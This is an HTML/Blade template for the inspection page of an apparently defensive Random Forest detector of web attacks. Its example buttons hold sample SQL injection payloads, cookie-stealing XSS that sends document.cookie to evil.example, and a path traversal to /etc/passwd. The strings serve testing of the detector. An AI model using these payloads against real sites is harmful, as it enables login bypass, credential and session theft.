<section data-view="inspect" data-title="Inspeksi" hidden>
  <div class="mb-6 flex flex-wrap items-end justify-between gap-4">
    <div>
      <h2 class="text-xl">Inspeksi permintaan</h2>
      <p class="mt-1 max-w-2xl text-sm text-slate-600 dark:text-slate-400">
        Kirim payload ke model Random Forest. Setiap hasil disimpan ke log forensik.
      </p>
    </div>
    <div class="segmented" role="tablist" aria-label="Mode inspeksi">
      <button type="button" role="tab" id="mode-tab-payload" aria-selected="true" aria-controls="mode-payload" data-mode="payload">Payload</button>
      <button type="button" role="tab" id="mode-tab-http" aria-selected="false" aria-controls="mode-http" data-mode="http">HTTP request</button>
    </div>
  </div>

  <div class="grid gap-6 xl:grid-cols-5">
    <div class="xl:col-span-3">
      {{-- Mode: single payload --}}
      <form id="mode-payload" role="tabpanel" aria-labelledby="mode-tab-payload" class="card card-body space-y-5" novalidate>
        <div>
          <label for="payload-input" class="field-label">Payload</label>
          <textarea id="payload-input" name="payload" rows="7" class="input input-mono" spellcheck="false"
            placeholder="admin' OR '1'='1' --" required></textarea>
          <p class="field-hint">Satu nilai mentah, misalnya isi kolom form atau parameter query. Input ter-encode URL otomatis di-decode.</p>
        </div>

        <div>
          <p class="field-label">Contoh</p>
          <div class="flex flex-wrap gap-2">
            <button type="button" class="chip" data-example="laptop asus rog strix 32gb">Pencarian normal</button>
            <button type="button" class="chip" data-example="admin' OR '1'='1' --">SQLi: bypass login</button>
            <button type="button" class="chip" data-example="1' UNION SELECT null, username, password FROM users --">SQLi: UNION</button>
            <button type="button" class="chip" data-example="<script>fetch('https://evil.example/?c='+document.cookie)</script>">XSS: curi cookie</button>
            <button type="button" class="chip" data-example="<img src=x onerror=alert(document.domain)>">XSS: onerror</button>
            <button type="button" class="chip" data-example="../../../../etc/passwd">Path traversal</button>
          </div>
        </div>

        <div class="flex flex-wrap items-center gap-3">
          <button type="submit" class="btn btn-primary">
            <i data-lucide="scan-search" aria-hidden="true"></i> <span data-label>Periksa payload</span>
          </button>
          <span class="text-sm text-slate-600 dark:text-slate-400">atau tekan <kbd class="rounded border border-slate-300 dark:border-slate-700 px-1">Ctrl</kbd> + <kbd class="rounded border border-slate-300 dark:border-slate-700 px-1">Enter</kbd></span>
        </div>
      </form>

      {{-- Mode: full HTTP request --}}
      <form id="mode-http" role="tabpanel" aria-labelledby="mode-tab-http" class="card card-body space-y-5" novalidate hidden>
        <p class="text-sm text-slate-600 dark:text-slate-400">
          Simulasi permintaan dari website lain. URL, query string, dan body diperiksa bersama, sama seperti
          endpoint <code class="text-slate-900 dark:text-slate-100">POST /api/v1/inspect-traffic</code>.
        </p>

        <div class="grid gap-4 sm:grid-cols-[8rem_1fr]">
          <div>
            <label for="http-method" class="field-label">Method</label>
            <select id="http-method" name="method" class="input">
              <option>GET</option><option>POST</option><option>PUT</option><option>PATCH</option><option>DELETE</option>
            </select>
          </div>
          <div>
            <label for="http-url" class="field-label">URL</label>
            <input id="http-url" name="url" type="text" class="input input-mono" placeholder="https://toko.example/api/search" spellcheck="false">
          </div>
        </div>

        <div>
          <label for="http-query" class="field-label">Query string</label>
          <input id="http-query" name="query_params" type="text" class="input input-mono" placeholder="q=sepatu&page=2" spellcheck="false">
        </div>

        <div>
          <label for="http-body" class="field-label">Body</label>
          <textarea id="http-body" name="body" rows="4" class="input input-mono" placeholder='{"comment": "Produk bagus"}' spellcheck="false"></textarea>
        </div>

        <div>
          <label for="http-ip" class="field-label">IP klien <span class="font-normal text-slate-600 dark:text-slate-400">(opsional)</span></label>
          <input id="http-ip" name="ip_address" type="text" class="input input-mono sm:max-w-xs" placeholder="203.0.113.10" spellcheck="false">
          <p class="field-hint">Dicatat di log sebagai asal permintaan. Kosongkan untuk memakai IP Anda.</p>
        </div>

        <div>
          <p class="field-label">Contoh</p>
          <div class="flex flex-wrap gap-2">
            <button type="button" class="chip" data-scenario='{"method":"GET","url":"https://toko.example/api/catalog","query_params":"category=fashion&sort=popular","body":""}'>Belanja normal</button>
            <button type="button" class="chip" data-scenario='{"method":"POST","url":"https://kampus.example/login","query_params":"","body":"username=admin%27%20OR%201%3D1--&password=x"}'>SQLi di form login</button>
            <button type="button" class="chip" data-scenario='{"method":"POST","url":"https://blog.example/comments","query_params":"","body":"{\"content\": \"<script>document.location=\\\"https://evil.example/?c=\\\"+document.cookie</script>\"}"}'>XSS di komentar</button>
          </div>
        </div>

        <button type="submit" class="btn btn-primary">
          <i data-lucide="send" aria-hidden="true"></i> <span data-label>Periksa request</span>
        </button>
      </form>
    </div>

    {{-- Shared result panel --}}
    <div class="xl:col-span-2">
      <div class="card" aria-live="polite">
        <div class="card-header">
          <h3 class="card-title">Hasil</h3>
          <span id="result-log-link"></span>
        </div>

        <div id="result-empty" class="card-body text-sm text-slate-600 dark:text-slate-400">
          Hasil pemeriksaan akan muncul di sini.
        </div>

        <div id="result-error" class="card-body" hidden>
          <div class="flex gap-2.5 rounded-md border border-danger-line bg-danger-soft px-3.5 py-3 text-sm text-danger-text">
            <i data-lucide="circle-alert" class="size-4 mt-0.5 shrink-0" aria-hidden="true"></i>
            <span id="result-error-text"></span>
          </div>
        </div>

        <div id="result-body" class="card-body space-y-5" hidden>
          <div id="result-verdict" class="flex items-start gap-3 rounded-md border px-4 py-3">
            <i id="result-verdict-icon" data-lucide="shield-check" class="size-6 shrink-0" aria-hidden="true"></i>
            <div>
              <p id="result-verdict-title" class="font-semibold"></p>
              <p id="result-verdict-type" class="text-sm"></p>
            </div>
          </div>

          <dl class="grid grid-cols-2 gap-x-4 gap-y-4 text-sm">
            <div>
              <dt class="text-slate-600 dark:text-slate-400">Keyakinan model</dt>
              <dd class="mt-1 font-semibold tabular-nums text-slate-900 dark:text-slate-100" id="result-confidence"></dd>
            </div>
            <div>
              <dt class="text-slate-600 dark:text-slate-400">Tingkat risiko</dt>
              <dd class="mt-1" id="result-risk"></dd>
            </div>
            <div>
              <dt class="text-slate-600 dark:text-slate-400">Mesin deteksi</dt>
              <dd class="mt-1 text-slate-900 dark:text-slate-100" id="result-engine"></dd>
            </div>
            <div>
              <dt class="text-slate-600 dark:text-slate-400">Waktu inferensi</dt>
              <dd class="mt-1 tabular-nums text-slate-900 dark:text-slate-100" id="result-latency"></dd>
            </div>
          </dl>

          <div>
            <p class="text-sm text-slate-600 dark:text-slate-400">Rekomendasi</p>
            <p id="result-mitigation" class="mt-1 text-sm text-slate-900 dark:text-slate-100"></p>
          </div>

          <details class="group">
            <summary class="cursor-pointer text-sm font-medium text-blue-700 dark:text-blue-400 hover:underline">Respons JSON</summary>
            <pre id="result-json" class="code-block mt-3 max-h-72"></pre>
          </details>
        </div>
      </div>
    </div>
  </div>
</section>
